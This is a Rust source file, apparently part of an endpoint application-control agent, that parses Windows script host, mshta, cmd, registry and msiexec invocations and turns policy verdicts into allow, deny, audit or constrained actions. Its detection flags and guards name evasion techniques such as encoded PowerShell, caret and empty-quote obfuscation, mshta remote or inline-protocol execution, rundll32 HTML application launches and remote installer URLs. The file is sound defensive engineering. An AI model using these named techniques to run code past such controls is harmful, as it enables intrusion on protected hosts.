//! Typed agent-side script enforcement adapters (#93, #98).
//!
//! Each adapter wraps a specific script host, installer, or interpreter
//! (`wscript`/`cscript`, `mshta`, `cmd`, `reg`/`regedit`/`regini`,
//! `msiexec`/`wusa`, `hh`, `control`, `java`/`javaw`/`javaws`,
//! `python`/`pythonw`/`py`, plus any built-in or policy-configured
//! [`Processor`] from [`ScriptRegistry`]).
//!
//! Adapters are pure over [`ScriptInvocation`] (with optional pre-loaded
//! target file bytes for WSF `<script src="...">`, JAR signature, and Python
//! launcher-stub inspection), keep `#![forbid(unsafe_code)]`, and expose:
//! - multi-attribute processor identification (`identify_processor`),
//! - command-line target extraction and obfuscation flagging,
//! - adapter-specific policy guard checks (for example WSH `//E:` engine
//!   overrides, `mshta` inline protocol / remote URL blocking, `cmd`
//!   chaining/interactive guards, `msiexec` remote URL / admin install
//!   guards, `hh -decompile`, `java` remote JNLP / unpacked classpath /
//!   signed-only JAR checks, and `python` `-c` / `-m` / user-installed
//!   interpreter / launcher-stub checks), and
//! - structured [`AdapterAction`] enforcement decisions with kernel-pre-create
//!   vs user-mode `weak_enforcement` surface tagging and bounded timeout
//!   handling.

#![forbid(unsafe_code)]

use std::collections::{BTreeMap, BTreeSet};
use std::time::Duration;

use palisade_fileid::script::jar::{JarOptions, JarSignatureReport, JarSigningState, verify_jar};
use palisade_fileid::script::python_stub::{PythonStubReport, inspect_python_stub};
use palisade_policy::context::ProcessAncestor;
use palisade_policy::context::cmdline::{
    NormalizedCommandLine, normalize_cmdline, normalize_dashes, split_args, strip_cmd_obfuscation,
};
use palisade_policy::model::ControlLevel;
use palisade_policy::scripts::{
    ArgExtractorKind, CmdMode, EffectiveScriptMode, ExtractedTarget, JavaMode, Processor,
    ProcessorCandidate, ProcessorMatch, PythonMode, ScriptRegistry, ScriptSettings, ScriptTypeId,
    TargetKind, extract_for_kind, identify_processor,
};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

/// Minimum configurable adapter decision timeout in milliseconds (#93).
pub const MIN_DECISION_TIMEOUT_MS: u64 = 250;
/// Default adapter decision timeout in milliseconds (#93).
pub const DEFAULT_DECISION_TIMEOUT_MS: u64 = 2_000;
/// Maximum configurable adapter decision timeout in milliseconds (#93).
pub const MAX_DECISION_TIMEOUT_MS: u64 = 10_000;
/// Maximum recursion depth when resolving WSF `<script src="...">` includes (#93).
pub const MAX_WSF_INCLUDE_DEPTH: usize = 8;

/// Behaviour when an adapter decision exceeds its timeout budget (#93).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TimeoutAction {
    /// Fail closed: deny execution in enforce mode (default, ADR 0012).
    #[default]
    FailClosed,
    /// Fail open: allow execution and emit a `timeout_allowed` telemetry event.
    FailOpen,
}

/// Timeout budget configuration for script adapter evaluation (#93).
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct TimeoutPolicy {
    /// Timeout budget in milliseconds (clamped to `250..=10_000`).
    pub timeout_ms: u64,
    /// Action taken in enforce mode when evaluation times out.
    pub on_timeout: TimeoutAction,
}

impl Default for TimeoutPolicy {
    fn default() -> Self {
        Self {
            timeout_ms: DEFAULT_DECISION_TIMEOUT_MS,
            on_timeout: TimeoutAction::FailClosed,
        }
    }
}

impl TimeoutPolicy {
    /// Creates a bounded [`TimeoutPolicy`], clamping `timeout_ms` into
    /// [`MIN_DECISION_TIMEOUT_MS`]..=[`MAX_DECISION_TIMEOUT_MS`].
    #[must_use]
    pub fn new(timeout_ms: u64, on_timeout: TimeoutAction) -> Self {
        Self {
            timeout_ms: timeout_ms.clamp(MIN_DECISION_TIMEOUT_MS, MAX_DECISION_TIMEOUT_MS),
            on_timeout,
        }
    }

    /// Returns the timeout budget as a [`Duration`].
    #[must_use]
    pub fn duration(&self) -> Duration {
        Duration::from_millis(
            self.timeout_ms
                .clamp(MIN_DECISION_TIMEOUT_MS, MAX_DECISION_TIMEOUT_MS),
        )
    }
}

/// Enforcement interception mechanism active on the host (#93).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum EnforcementSurface {
    /// Pre-execution kernel callback / minifilter (`CreationStatus` deny before first instruction).
    #[default]
    KernelPreCreate,
    /// User-mode fallback (`suspend + evaluate + terminate`), marked `weak_enforcement` in telemetry.
    UserModeSuspendFallback,
}

/// Obfuscation or evasion technique observed while parsing a script invocation.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ObfuscationFlag {
    /// `cmd.exe` caret (`^`) escaping outside double quotes.
    CaretEscapes,
    /// Empty paired quotes (`""`) used to split tokens (e.g. `pow""ershell`).
    EmptyQuoteSplitting,
    /// Unicode dash variants (`–`, `—`, `―`, `−`) substituted for ASCII `-`.
    UnicodeDashes,
    /// PowerShell `-EncodedCommand` / `-EncodedArguments` Base64 payload.
    PowerShellEncodedCommand,
    /// Explicit WSH `//E:<engine>` script engine override.
    EngineOverride,
    /// Script target hosted in an NTFS alternate data stream (`file.txt:stream`).
    AlternateDataStream,
    /// Remote HTTP(S)/FTP URL target passed to a script host or installer.
    RemoteUrlTarget,
    /// `cmd.exe` command chaining or redirection (`&`, `&&`, `||`, `|`, `>`).
    CmdCommandChaining,
    /// Silent installer flag (`/q`, `/qn`, `/quiet`) combined with package launch.
    SilentInstallerFlags,
    /// Interpreter binary executed under a renamed on-disk filename.
    RenamedInterpreter,
    /// Interpreter binary executed outside its canonical install locations.
    RelocatedInterpreter,
}

/// Observed process creation input handed to a [`ScriptAdapter`] (#93, #98).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ScriptInvocation {
    /// Process ID of the newly created or evaluated interpreter process.
    pub pid: u32,
    /// Process start timestamp in Unix milliseconds (for PID-reuse safety).
    pub start_time_ms: i64,
    /// Full path of the interpreter image (normalised if known).
    pub image_path: String,
    /// On-disk file name (if omitted, derived from `image_path`).
    pub file_name: Option<String>,
    /// PE version-resource `OriginalFileName`.
    pub original_filename: Option<String>,
    /// PE version-resource `ProductName`.
    pub product_name: Option<String>,
    /// Verified leaf signer publisher name.
    pub publisher: Option<String>,
    /// Lowercase SHA-256 hex digest of the interpreter image.
    pub image_sha256: Option<String>,
    /// Optional content-classifier tags on the interpreter image.
    pub content_tags: Vec<String>,
    /// Raw process command line captured at creation.
    pub command_line: String,
    /// Current working directory of the process, if known.
    pub cwd: Option<String>,
    /// User SID executing the process.
    pub user_sid: Option<String>,
    /// User account name (`DOMAIN\user`).
    pub user_account_name: Option<String>,
    /// Token groups (SIDs).
    pub user_groups: Option<Vec<String>>,
    /// Whether the user token holds local administrator privileges.
    pub is_admin: bool,
    /// Whether the token is elevated.
    pub is_elevated: bool,
    /// Declared immediate parent process.
    pub parent: ProcessAncestor,
    /// Grandparent process.
    pub grandparent: ProcessAncestor,
    /// Spoof-aware creating process (`PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`).
    pub creator: ProcessAncestor,
    /// Out-of-tree logical parent (COM/WMI/TaskScheduler correlation).
    pub logical_parent: ProcessAncestor,
    /// Full ancestor chain, nearest first (capped at 16).
    pub ancestors: Vec<ProcessAncestor>,
    /// Optional pre-loaded file bytes keyed by raw or normalised target path
    /// (used for deterministic WSF `<script src>`, JAR manifest/signature, and
    /// Python launcher-stub inspection without performing unbounded I/O).
    pub target_bytes: BTreeMap<String, Vec<u8>>,
    /// Optional interpreter binary bytes (for distlib/pip console-script stub inspection).
    pub image_bytes: Option<Vec<u8>>,
}

impl ScriptInvocation {
    /// Returns the on-disk file name of the interpreter image.
    #[must_use]
    pub fn effective_file_name(&self) -> &str {
        if let Some(ref name) = self.file_name {
            name.as_str()
        } else {
            self.image_path
                .rsplit(['\\', '/'])
                .next()
                .unwrap_or(&self.image_path)
        }
    }

    /// Builds a [`ProcessorCandidate`] view for multi-attribute processor matching.
    #[must_use]
    pub fn as_processor_candidate(&self) -> ProcessorCandidate<'_> {
        ProcessorCandidate {
            image_path: (!self.image_path.is_empty()).then_some(self.image_path.as_str()),
            file_name: Some(self.effective_file_name()),
            original_filename: self.original_filename.as_deref(),
            publisher: self.publisher.as_deref(),
            product: self.product_name.as_deref(),
            sha256: self.image_sha256.as_deref(),
            content_tags: &self.content_tags,
        }
    }

    /// Looks up pre-loaded bytes for `path` (case-insensitive on Windows-style paths).
    #[must_use]
    pub fn lookup_target_bytes(&self, path: &str) -> Option<&[u8]> {
        if let Some(bytes) = self.target_bytes.get(path) {
            return Some(bytes.as_slice());
        }
        let lower = path.to_ascii_lowercase();
        self.target_bytes
            .iter()
            .find(|(k, _)| k.to_ascii_lowercase() == lower)
            .map(|(_, v)| v.as_slice())
    }
}

/// Enriched script target extracted by an adapter (#93, #98).
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
pub struct ScriptTarget {
    /// Raw target token from the command line.
    pub raw: String,
    /// Cleaned path (or relative path) when file-backed.
    pub path: Option<String>,
    /// Resolved canonical path (`\\?\` stripped, relative joined with `cwd` when known).
    pub resolved_path: Option<String>,
    /// Target classification (`file`, `url`, `inline_code`, `protocol_script`, etc.).
    pub kind: TargetKind,
    /// Resolved script type slug (e.g. `vbscript`, `html_application`, `batch`, `java_archive`).
    pub script_type: String,
    /// Whether the target is a remote URL or UNC network share.
    pub is_remote: bool,
    /// Whether the target points to an NTFS alternate data stream (`file.txt:evil.vbs`).
    pub is_ads: bool,
    /// Explicit engine override (`cscript //E:jscript`), if present.
    pub engine_override: Option<String>,
    /// Semantic action hint (`msi_uninstall`, `msi_admin_install`, `hh_decompile`, `cmd_chained`, etc.).
    pub action_hint: Option<String>,
    /// Flat SHA-256 hex digest of the target content, when target bytes were supplied.
    pub content_hash: Option<String>,
    /// BOM-stripped LF-normalised SHA-256 hex digest, when target bytes were supplied.
    pub normalised_hash: Option<String>,
    /// External `<script src="...">` references discovered inside a `.wsf` target.
    pub wsf_external_refs: Vec<String>,
    /// Pure-Rust JAR signature verification report (for `.jar` targets with bytes supplied).
    pub jar_report: Option<JarSignatureReport>,
    /// Pure-Rust Python launcher-stub inspection report (for pip/distlib `.exe` shims).
    pub python_stub_report: Option<PythonStubReport>,
}

/// Structured output of [`ScriptAdapter::extract`].
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct AdapterExtraction {
    /// Adapter slug that handled this invocation.
    pub adapter_id: String,
    /// Multi-attribute processor match result, if matched via `ScriptRegistry`.
    pub processor_match: Option<ProcessorMatch>,
    /// Normalised command line produced by `palisade_policy::context::cmdline::normalize_cmdline`.
    pub normalized_cmdline: NormalizedCommandLine,
    /// Extracted and enriched script targets.
    pub targets: Vec<ScriptTarget>,
    /// Obfuscation or evasion flags observed during parsing.
    pub obfuscation_flags: BTreeSet<ObfuscationFlag>,
    /// Whether the invocation represents an interactive session with no script target.
    pub is_interactive: bool,
}

/// Severity of an adapter-specific guard finding.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum GuardSeverity {
    /// Informational / low severity.
    Info,
    /// Medium severity (e.g. unapproved script from user-writable path).
    Medium,
    /// High severity (e.g. LOLBin form, remote URL script, engine override).
    High,
    /// Critical severity (e.g. tamper or mandatory blocklist hit).
    Critical,
}

/// One guard violation raised directly by a typed [`ScriptAdapter`] before or alongside
/// policy rule evaluation.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct AdapterGuardFinding {
    /// Stable guard identifier (e.g. `wsh.engine_override_mismatch`, `mshta.inline_protocol`).
    pub guard_id: String,
    /// Human-readable reason for operators and end-user notifications.
    pub reason: String,
    /// Script type slug associated with the guard finding.
    pub script_type: String,
    /// Whether this finding is a mandatory blocklist-class deny that overrides allow rules.
    pub mandatory_block: bool,
    /// Severity of the finding.
    pub severity: GuardSeverity,
}

/// Notification policy for an [`AdapterAction`] (#93, #103).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum NotificationPolicy {
    /// Do not show a tray notification (for example `Constrained` outcomes).
    None,
    /// Show the standard block notification with script path and request-access action.
    #[default]
    Default,
    /// Show a rule-provided custom message (bounded to 2,048 bytes).
    CustomText(String),
}

/// Enforcement action produced by [`ScriptAdapter::enforce`] (#93).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "action", rename_all = "snake_case")]
pub enum AdapterAction {
    /// Permit script execution.
    Allow,
    /// Deny script execution prior to running any code.
    Deny {
        /// Stable rule or guard ID responsible for the block.
        rule_id: Option<String>,
        /// Human-readable explanation.
        reason: String,
        /// Tray notification behaviour.
        notification: NotificationPolicy,
    },
    /// Audit-mode observation: execution proceeds, `would_block` event emitted.
    AuditWouldBlock {
        /// Stable rule or guard ID that would have blocked.
        rule_id: Option<String>,
        /// Human-readable explanation.
        reason: String,
    },
    /// Permit execution under PowerShell Constrained Language Mode.
    Constrained {
        /// Explanation for telemetry (`notification` is suppressed by default).
        reason: String,
    },
    /// User-mode fallback enforcement (`suspend + evaluate + terminate`), flagged as
    /// `weak_enforcement` in telemetry and E17 coverage reports (#93).
    WeakEnforcement {
        /// Underlying rule or guard ID.
        rule_id: Option<String>,
        /// Explanation noting user-mode fallback surface.
        reason: String,
        /// Whether execution was terminated (`true`) or only audited (`false`).
        terminated: bool,
    },
}

/// Raw policy verdict passed into [`ScriptAdapter::enforce`].
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum AdapterVerdictInput {
    /// Execution is allowed.
    Allow,
    /// Execution is denied by rule or guard.
    Deny {
        /// Rule or guard ID.
        rule_id: Option<String>,
        /// Explanation.
        reason: String,
        /// Optional custom notification text (truncated to 2,048 bytes).
        custom_message: Option<String>,
    },
    /// Execution should be constrained (PowerShell CLM).
    Constrained {
        /// Explanation.
        reason: String,
    },
}

/// Common contract implemented by every script enforcement adapter (#93, #98).
pub trait ScriptAdapter: Send + Sync + std::fmt::Debug {
    /// Stable adapter identifier (e.g. `wsh`, `mshta`, `cmd`, `msiexec`, `python`).
    fn id(&self) -> &str;

    /// Default script type slug associated with this adapter.
    fn default_script_type(&self) -> &str;

    /// Returns `true` if this adapter handles `invocation`.
    fn matches(&self, invocation: &ScriptInvocation) -> bool;

    /// Extracts targets, normalises the command line, and collects obfuscation indicators.
    fn extract(
        &self,
        invocation: &ScriptInvocation,
        processor_match: Option<ProcessorMatch>,
    ) -> AdapterExtraction;

    /// Evaluates adapter-specific security guards against `settings`.
    fn evaluate_policy_guards(
        &self,
        invocation: &ScriptInvocation,
        extraction: &AdapterExtraction,
        settings: &ScriptSettings,
    ) -> Vec<AdapterGuardFinding>;

    /// Translates a verdict + effective script mode + enforcement surface into an [`AdapterAction`].
    fn enforce(
        &self,
        verdict: AdapterVerdictInput,
        effective_mode: EffectiveScriptMode,
        surface: EnforcementSurface,
    ) -> AdapterAction {
        enforce_common(verdict, effective_mode, surface)
    }
}

/// Default [`ScriptAdapter::enforce`] translation shared across adapters.
#[must_use]
pub fn enforce_common(
    verdict: AdapterVerdictInput,
    effective_mode: EffectiveScriptMode,
    surface: EnforcementSurface,
) -> AdapterAction {
    match verdict {
        AdapterVerdictInput::Allow => AdapterAction::Allow,
        AdapterVerdictInput::Constrained { reason } => AdapterAction::Constrained { reason },
        AdapterVerdictInput::Deny {
            rule_id,
            reason,
            custom_message,
        } => match effective_mode {
            EffectiveScriptMode::Disabled => AdapterAction::Allow,
            EffectiveScriptMode::Audit => AdapterAction::AuditWouldBlock { rule_id, reason },
            EffectiveScriptMode::Enforce => match surface {
                EnforcementSurface::KernelPreCreate => {
                    let notification = match custom_message {
                        Some(msg) => NotificationPolicy::CustomText(truncate_bytes(&msg, 2048)),
                        None => NotificationPolicy::Default,
                    };
                    AdapterAction::Deny {
                        rule_id,
                        reason,
                        notification,
                    }
                }
                EnforcementSurface::UserModeSuspendFallback => AdapterAction::WeakEnforcement {
                    rule_id,
                    reason,
                    terminated: true,
                },
            },
        },
    }
}

/// Windows Script Host (`wscript.exe` / `cscript.exe`) enforcement adapter (#93).
#[derive(Clone, Debug, Default)]
pub struct WshAdapter;

impl ScriptAdapter for WshAdapter {
    fn id(&self) -> &str {
        "wsh"
    }

    fn default_script_type(&self) -> &str {
        ScriptTypeId::VBSCRIPT
    }

    fn matches(&self, invocation: &ScriptInvocation) -> bool {
        matches_any_name(invocation, &["wscript.exe", "cscript.exe"])
    }

    fn extract(
        &self,
        invocation: &ScriptInvocation,
        processor_match: Option<ProcessorMatch>,
    ) -> AdapterExtraction {
        let mut extraction = build_extraction(
            self.id(),
            &ArgExtractorKind::Wsh,
            self.default_script_type(),
            invocation,
            processor_match,
        );

        // Parse WSF `<script src="...">` external references up to depth 8.
        let mut extra_targets = Vec::new();
        for target in &mut extraction.targets {
            if target.engine_override.is_some() {
                extraction
                    .obfuscation_flags
                    .insert(ObfuscationFlag::EngineOverride);
            }
            let is_wsf = target.script_type == ScriptTypeId::WSF
                || target
                    .resolved_path
                    .as_deref()
                    .is_some_and(|p| p.to_ascii_lowercase().ends_with(".wsf"));
            if is_wsf
                && let Some(ref resolved) = target.resolved_path
                && let Some(bytes) = invocation
                    .lookup_target_bytes(resolved)
                    .or_else(|| {
                        target
                            .path
                            .as_deref()
                            .and_then(|p| invocation.lookup_target_bytes(p))
                    })
                    .or_else(|| invocation.lookup_target_bytes(&target.raw))
            {
                let mut visited = BTreeSet::new();
                visited.insert(resolved.to_ascii_lowercase());
                let refs = collect_wsf_script_refs(
                    bytes,
                    parent_dir(resolved),
                    invocation,
                    &mut visited,
                    0,
                );
                let mut raw_refs = Vec::with_capacity(refs.len());
                for (src, child_resolved) in refs {
                    raw_refs.push(src.clone());
                    let is_remote = is_remote_url(&src) || is_unc_path(&src);
                    if is_remote {
                        extraction
                            .obfuscation_flags
                            .insert(ObfuscationFlag::RemoteUrlTarget);
                    }
                    let kind = if is_remote_url(&src) {
                        TargetKind::Url
                    } else {
                        TargetKind::File
                    };
                    let script_type = infer_wsh_type(&src).to_owned();
                    let (content_hash, normalised_hash) = child_resolved
                        .as_deref()
                        .and_then(|p| invocation.lookup_target_bytes(p))
                        .or_else(|| invocation.lookup_target_bytes(&src))
                        .map_or((None, None), hash_script_bytes);
                    extra_targets.push(ScriptTarget {
                        raw: src.clone(),
                        path: (kind == TargetKind::File).then(|| src.clone()),
                        resolved_path: child_resolved,
                        kind,
                        script_type,
                        is_remote,
                        is_ads: has_ads_stream(&src),
                        engine_override: target.engine_override.clone(),
                        action_hint: Some("wsf_external_script".to_owned()),
                        content_hash,
                        normalised_hash,
                        wsf_external_refs: Vec::new(),
                        jar_report: None,
                        python_stub_report: None,
                    });
                }
                target.wsf_external_refs = raw_refs;
            }
        }
        extraction.targets.extend(extra_targets);
        extraction
    }

    fn evaluate_policy_guards(
        &self,
        invocation: &ScriptInvocation,
        extraction: &AdapterExtraction,
        settings: &ScriptSettings,
    ) -> Vec<AdapterGuardFinding> {
        let mut findings =
            common_guards(invocation, extraction, settings, self.default_script_type());

        for target in &extraction.targets {
            if target.kind == TargetKind::Stdin {
                findings.push(AdapterGuardFinding {
                    guard_id: "wsh.stdin_blocked".to_owned(),
                    reason: "Interactive WSH stdin execution without a script file is blocked."
                        .to_owned(),
                    script_type: target.script_type.clone(),
                    mandatory_block: false,
                    severity: GuardSeverity::High,
                });
            }
            if let Some(ref engine) = target.engine_override {
                let mismatched = target
                    .resolved_path
                    .as_deref()
                    .is_none_or(|p| !wsh_engine_matches_extension(engine, p));
                if mismatched {
                    findings.push(AdapterGuardFinding {
                        guard_id: "wsh.engine_override_mismatch".to_owned(),
                        reason: format!(
                            "WSH //E:{engine} engine override does not match target extension ({}).",
                            target.raw
                        ),
                        script_type: target.script_type.clone(),
                        mandatory_block: true,
                        severity: GuardSeverity::High,
                    });
                }
            }
            if target.kind == TargetKind::Url
                && target.action_hint.as_deref() == Some("wsf_external_script")
            {
                findings.push(AdapterGuardFinding {
                    guard_id: "wsh.wsf_remote_include".to_owned(),
                    reason: format!(
                        "WSF file references remote external script `{}`.",
                        safe_guard_target_label(target)
                    ),
                    script_type: ScriptTypeId::WSF.to_owned(),
                    mandatory_block: true,
                    severity: GuardSeverity::High,
                });
            }
            if target.is_remote && settings.wsh.block_network_scripts {
                findings.push(AdapterGuardFinding {
                    guard_id: "wsh.network_script_blocked".to_owned(),
                    reason: format!(
                        "WSH script execution from network path `{}` is blocked by policy.",
                        target.raw
                    ),
                    script_type: target.script_type.clone(),
                    mandatory_block: false,
                    severity: GuardSeverity::High,
                });
            }
        }
        findings
    }
}

/// HTML Application (`mshta.exe` / `rundll32 mshtml.dll,RunHTMLApplication`) adapter (#93).
#[derive(Clone, Debug, Default)]
pub struct MshtaAdapter;

impl ScriptAdapter for MshtaAdapter {
    fn id(&self) -> &str {
        "mshta"
    }

    fn default_script_type(&self) -> &str {
        ScriptTypeId::HTML_APPLICATION
    }

    fn matches(&self, invocation: &ScriptInvocation) -> bool {
        if matches_any_name(invocation, &["mshta.exe"]) {
            return true;
        }
        if matches_any_name(invocation, &["rundll32.exe"]) {
            return rundll32_invokes_html_application(&invocation.command_line);
        }
        false
    }

    fn extract(
        &self,
        invocation: &ScriptInvocation,
        processor_match: Option<ProcessorMatch>,
    ) -> AdapterExtraction {
        let is_rundll = matches_any_name(invocation, &["rundll32.exe"]);
        let kind = if is_rundll {
            ArgExtractorKind::Rundll32
        } else {
            ArgExtractorKind::Mshta
        };
        let mut extraction = build_extraction(
            self.id(),
            &kind,
            self.default_script_type(),
            invocation,
            processor_match,
        );
        // Handle space-separated `rundll32.exe mshtml[.dll] RunHTMLApplication <payload>`
        // identically to the comma-separated form so protocol/URL guards always run.
        if is_rundll
            && let Some(payload) = rundll32_space_separated_html_payload(&invocation.command_line)
            && !extraction
                .targets
                .iter()
                .any(|t| matches!(t.kind, TargetKind::ProtocolScript | TargetKind::Url))
        {
            let is_url = is_remote_url(&payload);
            if is_url {
                extraction
                    .obfuscation_flags
                    .insert(ObfuscationFlag::RemoteUrlTarget);
            }
            let raw_target = ExtractedTarget {
                raw: payload,
                normalized_path: None,
                kind: if is_url {
                    TargetKind::Url
                } else {
                    TargetKind::ProtocolScript
                },
                script_type_hint: Some(ScriptTypeId::HTML_APPLICATION.to_owned()),
                is_remote: is_url,
                is_ads: false,
                engine_override: None,
                action_hint: Some("rundll32_html_application".to_owned()),
            };
            extraction.targets.push(enrich_target(
                raw_target,
                self.default_script_type(),
                invocation,
            ));
        }
        extraction
    }

    fn evaluate_policy_guards(
        &self,
        invocation: &ScriptInvocation,
        extraction: &AdapterExtraction,
        settings: &ScriptSettings,
    ) -> Vec<AdapterGuardFinding> {
        let mut findings =
            common_guards(invocation, extraction, settings, self.default_script_type());

        if settings.wsh.deny_mshta && !invocation.is_admin {
            findings.push(AdapterGuardFinding {
                guard_id: "mshta.deny_for_non_admins".to_owned(),
                reason: "mshta.exe execution is denied for standard users (ISM-1491/ISM-1544)."
                    .to_owned(),
                script_type: ScriptTypeId::HTML_APPLICATION.to_owned(),
                mandatory_block: true,
                severity: GuardSeverity::High,
            });
        }

        for target in &extraction.targets {
            if target.kind == TargetKind::ProtocolScript {
                findings.push(AdapterGuardFinding {
                    guard_id: "mshta.inline_protocol_blocked".to_owned(),
                    reason: format!(
                        "mshta inline protocol script `{}` is unconditionally blocked.",
                        safe_guard_target_label(target)
                    ),
                    script_type: ScriptTypeId::HTML_APPLICATION.to_owned(),
                    mandatory_block: true,
                    severity: GuardSeverity::High,
                });
            } else if target.kind == TargetKind::Url {
                findings.push(AdapterGuardFinding {
                    guard_id: "mshta.remote_url_blocked".to_owned(),
                    reason: format!(
                        "mshta remote URL execution `{}` is unconditionally blocked.",
                        safe_guard_target_label(target)
                    ),
                    script_type: ScriptTypeId::HTML_APPLICATION.to_owned(),
                    mandatory_block: true,
                    severity: GuardSeverity::High,
                });
            }
        }
        findings
    }
}

/// Command Prompt (`cmd.exe`) and `.bat`/`.cmd` batch enforcement adapter (#93).
#[derive(Clone, Debug, Default)]
pub struct CmdAdapter;

impl ScriptAdapter for CmdAdapter {
    fn id(&self) -> &str {
        "cmd"
    }

    fn default_script_type(&self) -> &str {
        ScriptTypeId::BATCH
    }

    fn matches(&self, invocation: &ScriptInvocation) -> bool {
        matches_any_name(invocation, &["cmd.exe"])
    }

    fn extract(
        &self,
        invocation: &ScriptInvocation,
        processor_match: Option<ProcessorMatch>,
    ) -> AdapterExtraction {
        let mut extraction = build_extraction(
            self.id(),
            &ArgExtractorKind::Cmd,
            self.default_script_type(),
            invocation,
            processor_match,
        );
        detect_cmd_obfuscation(&invocation.command_line, &mut extraction.obfuscation_flags);
        if has_cmd_chaining(&invocation.command_line) {
            extraction
                .obfuscation_flags
                .insert(ObfuscationFlag::CmdCommandChaining);
        }
        // `/c` runs a command and exits; `/k` and bare `cmd.exe` leave an interactive shell open.
        extraction.is_interactive =
            !has_cmd_non_interactive_exec_flag(&extraction.normalized_cmdline.args);
        extraction
    }

    fn evaluate_policy_guards(
        &self,
        invocation: &ScriptInvocation,
        extraction: &AdapterExtraction,
        settings: &ScriptSettings,
    ) -> Vec<AdapterGuardFinding> {
        let mut findings =
            common_guards(invocation, extraction, settings, self.default_script_type());

        if settings.cmd.mode == CmdMode::Off {
            return Vec::new();
        }
        if extraction.is_interactive
            && (settings.cmd.block_interactive_for_non_admins
                || settings.cmd.mode == CmdMode::Strict)
            && !invocation.is_admin
        {
            findings.push(AdapterGuardFinding {
                guard_id: "cmd.interactive_non_admin_blocked".to_owned(),
                reason:
                    "Interactive cmd.exe sessions are blocked for non-administrators (ISM-1491)."
                        .to_owned(),
                script_type: ScriptTypeId::COMMAND.to_owned(),
                mandatory_block: false,
                severity: GuardSeverity::Medium,
            });
        }
        if settings.cmd.mode == CmdMode::Strict
            && extraction
                .obfuscation_flags
                .contains(&ObfuscationFlag::CmdCommandChaining)
            && !invocation.is_admin
        {
            findings.push(AdapterGuardFinding {
                guard_id: "cmd.special_char_chaining_blocked".to_owned(),
                reason: "cmd.exe command chaining/redirection (&, &&, ||, |, >) is blocked in strict batch mode."
                    .to_owned(),
                script_type: ScriptTypeId::BATCH.to_owned(),
                mandatory_block: false,
                severity: GuardSeverity::High,
            });
        }
        findings
    }
}

/// Registry script (`reg.exe`, `regedit.exe`, `regini.exe`) enforcement adapter (#93).
#[derive(Clone, Debug, Default)]
pub struct RegistryAdapter;

impl ScriptAdapter for RegistryAdapter {
    fn id(&self) -> &str {
        "registry"
    }

    fn default_script_type(&self) -> &str {
        ScriptTypeId::REGISTRY_SCRIPT
    }

    fn matches(&self, invocation: &ScriptInvocation) -> bool {
        matches_any_name(invocation, &["reg.exe", "regedit.exe", "regini.exe"])
    }

    fn extract(
        &self,
        invocation: &ScriptInvocation,
        processor_match: Option<ProcessorMatch>,
    ) -> AdapterExtraction {
        build_extraction(
            self.id(),
            &ArgExtractorKind::Registry,
            self.default_script_type(),
            invocation,
            processor_match,
        )
    }

    fn evaluate_policy_guards(
        &self,
        invocation: &ScriptInvocation,
        extraction: &AdapterExtraction,
        settings: &ScriptSettings,
    ) -> Vec<AdapterGuardFinding> {
        common_guards(invocation, extraction, settings, self.default_script_type())
    }
}

/// Windows Installer (`msiexec.exe`) and Update Standalone Installer (`wusa.exe`) adapter (#98).
#[derive(Clone, Debug, Default)]
pub struct MsiWusaAdapter;

impl ScriptAdapter for MsiWusaAdapter {
    fn id(&self) -> &str {
        "msi_wusa"
    }

    fn default_script_type(&self) -> &str {
        ScriptTypeId::WINDOWS_INSTALLER
    }

    fn matches(&self, invocation: &ScriptInvocation) -> bool {
        matches_any_name(invocation, &["msiexec.exe", "wusa.exe"])
    }

    fn extract(
        &self,
        invocation: &ScriptInvocation,
        processor_match: Option<ProcessorMatch>,
    ) -> AdapterExtraction {
        let is_wusa = matches_any_name(invocation, &["wusa.exe"]);
        let kind = if is_wusa {
            ArgExtractorKind::Wusa
        } else {
            ArgExtractorKind::Msiexec
        };
        let default_type = if is_wusa {
            ScriptTypeId::MSU
        } else {
            ScriptTypeId::WINDOWS_INSTALLER
        };
        let mut extraction =
            build_extraction(self.id(), &kind, default_type, invocation, processor_match);
        if has_silent_installer_flag(&extraction.normalized_cmdline.args) {
            extraction
                .obfuscation_flags
                .insert(ObfuscationFlag::SilentInstallerFlags);
        }
        extraction
    }

    fn evaluate_policy_guards(
        &self,
        invocation: &ScriptInvocation,
        extraction: &AdapterExtraction,
        settings: &ScriptSettings,
    ) -> Vec<AdapterGuardFinding> {
        let mut findings =
            common_guards(invocation, extraction, settings, self.default_script_type());

        if settings.msi.mode == ControlLevel::Off {
            return Vec::new();
        }
        for target in &extraction.targets {
            if target.kind == TargetKind::Url {
                findings.push(AdapterGuardFinding {
                    guard_id: "msi.remote_url_install_blocked".to_owned(),
                    reason: format!(
                        "Remote HTTP(S) Windows Installer package `{}` is blocked.",
                        safe_guard_target_label(target)
                    ),
                    script_type: target.script_type.clone(),
                    mandatory_block: true,
                    severity: GuardSeverity::High,
                });
            }
            if matches!(
                target.action_hint.as_deref(),
                Some("msi_admin_install" | "msi_advertise")
            ) && !invocation.is_admin
            {
                findings.push(AdapterGuardFinding {
                    guard_id: "msi.admin_or_advertise_non_admin_blocked".to_owned(),
                    reason: format!(
                        "MSI administrative/advertised install (`{}`) is denied for non-administrators.",
                        target.action_hint.as_deref().unwrap_or("msi_admin_install")
                    ),
                    script_type: target.script_type.clone(),
                    mandatory_block: false,
                    severity: GuardSeverity::High,
                });
            }
        }
        findings
    }
}

